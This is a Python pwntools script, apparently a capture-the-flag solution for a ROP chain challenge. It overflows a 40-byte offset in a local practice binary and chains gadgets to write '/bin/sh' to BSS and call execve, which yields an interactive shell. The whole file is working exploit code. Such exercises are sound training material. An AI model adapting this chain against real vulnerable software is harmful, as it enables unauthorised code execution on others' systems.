#!/usr/bin/env python3
"""
solve.py — Challenge 04: ROP Chain
Technique: syscall execve('/bin/sh', NULL, NULL)
  - rax = 59   (execve syscall number)
  - rdi = ptr  to '/bin/sh\x00'
  - rsi = 0
  - rdx = 0
  - syscall
"""

from pwn import *

BINARY = './vuln'
elf    = ELF(BINARY, checksec=False)
rop    = ROP(elf)

context.binary    = elf
context.log_level = 'info'

OFFSET = 40   # 32 (buf) + 8 (saved RBP)

# ── Find gadgets ───────────────────────────────────────────────────────────
try:
    pop_rdi  = rop.find_gadget(['pop rdi', 'ret'])[0]
    pop_rsi  = rop.find_gadget(['pop rsi', 'pop r15', 'ret'])[0]
    pop_rdx  = rop.find_gadget(['pop rdx', 'ret'])[0]
    pop_rax  = rop.find_gadget(['pop rax', 'ret'])[0]
    syscall  = rop.find_gadget(['syscall', 'ret'])[0]
    mov_rdi  = rop.find_gadget(['mov qword ptr [rsi], rdi', 'ret'])[0]
    xor_rax  = rop.find_gadget(['xor rax, rax', 'ret'])[0]
except Exception as e:
    log.warning(f"Some gadgets not found via ROP: {e}")
    # Fallback: use ROPgadget or ropper manually

log.info(f"pop rdi  @ {hex(pop_rdi)}")
log.info(f"pop rsi  @ {hex(pop_rsi)}")
log.info(f"pop rdx  @ {hex(pop_rdx)}")
log.info(f"pop rax  @ {hex(pop_rax)}")
log.info(f"syscall  @ {hex(syscall)}")

# ── Write '/bin/sh' into writable memory ──────────────────────────────────
writable = elf.bss() + 0x100
log.info(f"writable @ {hex(writable)}")

BINSH = b'/bin/sh\x00'

# ── Build chain ────────────────────────────────────────────────────────────
# Step A: write '/bin/sh\x00' → writable address
#   rsi = writable
#   rdi = '/bin/sh\x00' (as 8-byte int)
#   mov [rsi], rdi

chain  = b'A' * OFFSET

# Write '/bin/sh\x00' to BSS
chain += p64(pop_rdi)
chain += p64(u64(BINSH))             # rdi = '/bin/sh\x00' as integer
chain += p64(pop_rsi)
chain += p64(writable)               # rsi = writable
chain += p64(0)                      # r15 padding
chain += p64(mov_rdi)                # [rsi] = rdi  →  mem[writable] = '/bin/sh'

# Step B: execve(writable, 0, 0)
chain += p64(pop_rdi)
chain += p64(writable)               # rdi = &'/bin/sh\x00'
chain += p64(pop_rsi)
chain += p64(0)                      # rsi = NULL
chain += p64(0)                      # r15 pad
chain += p64(pop_rdx)
chain += p64(0)                      # rdx = NULL
chain += p64(pop_rax)
chain += p64(59)                     # rax = 59 (execve)
chain += p64(syscall)                # syscall → execve('/bin/sh', NULL, NULL)

log.info(f"Chain length: {len(chain)} bytes")

# ── Fire ───────────────────────────────────────────────────────────────────
p = process(BINARY)
p.sendafter(b'Enter ROP payload: ', chain)
p.interactive()
